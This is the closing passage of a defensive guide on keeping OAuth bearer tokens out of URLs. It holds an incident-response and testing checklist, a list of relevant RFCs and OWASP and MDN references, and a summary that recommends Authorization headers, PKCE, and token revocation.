### 19.5. Incident Response and Testing

- [ ] Maintain a runbook classifying credential leaks: AT/RT/ID Token/code/session/link token.
- [ ] Upon detecting a leak, contain additional copies in logs/history/analytics/tickets/backups per policy.
- [ ] Revoke ATs per AS/RS capability and handle RT family/grant at the right scope; do not treat RFC 7009 `200` as proof all successors are dead.
- [ ] For offline JWT RSs, document the **window until `exp`**; if early blocking is required, add revocation-aware enforcement.
- [ ] Test referrer behavior under same-origin/cross-origin policies rather than assuming all browsers leak queries externally.
- [ ] Test query/path/fragment/redirect token exposure, URL analytics, proxies/APM, HTTP error messages, and link previews.
- [ ] Test OAuth callback code/state/PKCE/redirect exact matching, retry/replay, issuer mix-up, and session/tenant isolation.
- [ ] Test that CORS is not mistaken for authentication and sender-constrained ATs are not accepted as plain Bearer tokens.
- [ ] Measure leak events/token exposure windows, revocation propagation lag, and log redaction coverage.
- [ ] Use only **dummy tokens** in automated tests and documentation; never put production credentials in log samples or docs.

## 20. Foundational References

- **RFC 6750 — The OAuth 2.0 Authorization Framework: Bearer Token Usage:** Section `2.1` Authorization header, `2.2` form body, `2.3` URI query parameter (not recommended); security considerations.
- **RFC 9700 — Best Current Practice for OAuth 2.0 Security:** Authorization Code + PKCE, redirect/callback and token leakage protections, legacy flow restrictions, refresh token replay protection.
- **RFC 6749 — The OAuth 2.0 Authorization Framework:** Authorization Code Grant, `redirect_uri`, authorization/token endpoints, access/refresh tokens, and OAuth roles.
- **RFC 7636 — Proof Key for Code Exchange:** `S256`, code verifier/challenge, and mitigating code interception.
- **RFC 9207 — Authorization Server Issuer Identification:** Binding issuer in authorization responses when supported to mitigate AS mix-up.
- **RFC 9101 / RFC 9126 — JWT-Secured Authorization Request / Pushed Authorization Requests:** Methods to protect request parameters and reduce authorization request exposure depending on AS/client profile support.
- **RFC 7009 — OAuth 2.0 Token Revocation:** AT/RT revocation endpoint per AS capability, `token_type_hint`, `200 OK` semantics for unknown tokens.
- **RFC 7662 — OAuth 2.0 Token Introspection:** RS checking `active` state for opaque or revocation-aware access tokens, noting cache staleness.
- **RFC 7519 / RFC 9068:** JWT and JWT Profile for OAuth 2.0 Access Tokens; issuer, audience, token purpose, expiry, and JWT protection.
- **RFC 9449 / RFC 8705:** DPoP and mTLS sender-constrained access tokens; mitigating replay when only the token string leaks, without replacing revocation.
- **RFC 8628 — OAuth 2.0 Device Authorization Grant:** `user_code`/`device_code`, `verification_uri`, and `expires_in` for input-constrained devices.
- **RFC 9111 — HTTP Caching:** Cache directives and response storage mechanics, distinct from URL history/logs.
- **OpenID Connect Core 1.0 / OAuth 2.0 Form Post Response Mode / JARM:** OIDC response types/modes, front-channel ID Tokens, and hash bindings in relevant flows.
- **MDN: Referrer-Policy, History API, URL fragments, Content Security Policy, and Fetch API:** Browser behavior and defense limitations.
- **OWASP OAuth 2.0 Cheat Sheet / Session Management / Forgot Password Cheat Sheet:** Credential leakage, callbacks, URL token risks, session cookies, and secure reset/magic links.

**Key takeaway:** **A URL is an address meant to be displayed, forwarded, and logged—not a secret vault for OAuth tokens.** Placing Bearer **access tokens or refresh tokens** in queries, paths, fragments, or redirects can leak credentials through browser history, proxies/CDNs/APMs, referrers (depending on policy), analytics, link previews, or XSS. For APIs, prefer **`Authorization: Bearer` over HTTPS**; for RTs, use the **AS token endpoint**; for login, use **Authorization Code + PKCE**, protecting callback `code`/`state` and performing clean redirects. `Referrer-Policy`, CSP, cache headers, BFFs, and log redaction are **supplementary defenses** that cannot fix a flawed token-in-URL design. When leakage occurs, **identify token type and scope, revoke/rotate appropriately, verify RS enforcement, and remediate copies in logs/history/analytics**, while ensuring **issuer, audience, scope, lifetime, and per-resource permissions** are always enforced.
